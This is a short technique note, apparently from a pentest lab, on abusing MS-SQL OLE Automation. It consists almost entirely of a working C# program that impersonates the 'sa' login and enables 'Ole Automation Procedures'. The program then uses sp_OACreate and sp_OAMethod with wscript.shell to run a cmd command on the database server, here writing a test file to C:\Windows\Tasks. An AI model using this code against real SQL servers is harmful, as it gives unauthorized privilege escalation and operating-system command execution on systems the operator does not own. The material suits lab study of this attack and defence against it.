# sp\_OACreate and sp\_OAMethod

We could use 2 stored procedures to create and execute a new stored procedure based on OLE - Object Linking and Embedding

```csharp
using System;
using System.Collections.Generic;
using System.Linq;
using System.Text;
using System.Threading.Tasks;
using System.Data.SqlClient;

namespace SQLCE2
{
    internal class Program
    {   
        static void Main(string[] args)
        {   
            string sqlServer = "mssqlsrv.xdrlab.local";
            string database = "master";
            string conString = "Server = " + sqlServer + "; Database = " + database + "; Integrated Security = True;";
            SqlConnection con = new SqlConnection(conString);

            try 
            {   
                con.Open();
                Console.WriteLine("Auth success!");
            }   
            catch
            {   
                Console.WriteLine("Auth failed!");
                Environment.Exit(0);
            }   

            String impersonateUser = "EXECUTE AS LOGIN = 'sa';";
            String enable_ole = "EXEC sp_configure 'Ole Automation Procedures', 1; RECONFIGURE;";
            String execCmd = "DECLARE @myshell INT; EXEC sp_oacreate 'wscript.shell', @myshell OUTPUT; EXEC sp_oamethod @myshell, 'run', null, 'cmd /c \"echo Test > C:\\Windows\\Tasks\\file.txt\"';";

            SqlCommand command = new SqlCommand(impersonateUser, con);
            SqlDataReader reader = command.ExecuteReader();
            reader.Close();

            command = new SqlCommand(enable_ole, con);
            reader = command.ExecuteReader();
            reader.Close();

            command = new SqlCommand(execCmd, con);
            reader = command.ExecuteReader();
            reader.Close();

            con.Close();
        }   
    }   
}
```

And you can check on MS-SQL server to see if there is one file named file.txt under C:\Windows\Tasks\\
